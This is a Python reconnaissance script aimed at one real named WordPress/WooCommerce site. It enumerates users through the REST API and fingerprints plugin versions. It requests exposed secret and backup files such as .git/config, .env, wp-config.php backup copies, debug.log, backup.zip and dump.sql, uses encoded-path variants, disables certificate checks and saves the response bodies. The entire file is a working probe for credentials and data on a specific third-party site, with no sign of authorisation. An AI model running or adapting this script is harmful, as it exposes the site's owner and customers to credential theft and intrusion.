import json, re, sys
import requests
requests.packages.urllib3.disable_warnings()
sl = sys.argv[1] if len(sys.argv)>1 else "A"
UAS=["Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0 Safari/537.36",
" Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36",
"Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36"]
S=requests.Session(); S.headers.update({"User-Agent":UAS[ord(sl[0])%3].strip(),"Accept":"text/html,application/json,*/*;q=0.8","Accept-Language":"en-CA,en;q=0.9"})
B="https://seeds.ca"
def log(*a): print(*a,flush=True)
def full(r): return r.text
SL={
"A":[("/readme.html",12000),("/1/wp-json/",4000),("/1/wp-json/wp/v2/users",2500),("/",260000),("/1/",260000),
     ("/1/wp-content/plugins/woocommerce-paypal-payments/readme.txt",8000),("/1/wp-content/plugins/woocommerce/readme.txt",8000),
     ("/1/wp-content/plugins/woocommerce-paypal-payments/changelog.txt",8000),("/1/wp-content/plugins/gallery-videos/readme.txt",6000),
     ("/1/wp-content/plugins/woocommerce-paypal-payments/",4000)],
"B":[("/.git/config",4000),("/1/.git/config",4000),("/.git/config%20",4000),("/%2egit/config",4000),
     ("/.env%20",4000),("/1/.env",4000),("/1/wp-config.php.bak",5000),("/1/wp-config.php~",5000),
     ("/1/wp-config.php.save",5000),("/1/wp-config.txt",5000),("/1/wp-json/wp-toolkit/api",8000),("/1/wp-json/wp-abilities/v1",8000)],
"C":[("/1/wp-content/debug.log",20000),("/1/wp-content/plugins/woocommerce-paypal-payments/readme.txt",6000),
     ("/1/wp-content/plugins/woocommerce/readme.txt",6000),("/1/wp-content/plugins/",4000),
     ("/1/wp-content/uploads/2025/",4000),("/1/wp-content/uploads/2024/",4000),
     ("/1/wp-content/uploads/2023/",4000),("/1/wp-content/backups/",4000),("/1/wp-content/ai1wm-backups/",4000),
     ("/1/wp-content/uploads/backup.zip",2000),("/1/wp-content/uploads/dump.sql",2000),("/1/wp-content/updraft/",3000)],
}
items=SL[sl]; out={"slice":sl,"res":{}}
for p,cap in items:
    try: r=S.get(B+p,timeout=30,verify=False,allow_redirects=True)
    except Exception as e:
        out["res"][p]={"err":str(e)[:120]}; log("ERR",p,str(e)[:90]); continue
    b=full(r)
    rec={"s":r.status_code,"len":len(b),"ct":r.headers.get("content-type","")[:60],"body":b[:cap]}
    out["res"][p]=rec
    log("GET",p,rec["s"],rec["len"],"|",b[:150].replace("\n"," "))
json.dump(out,open("seeds3_out_%s.json"%sl,"w"),indent=1)
log("DONE",sl)
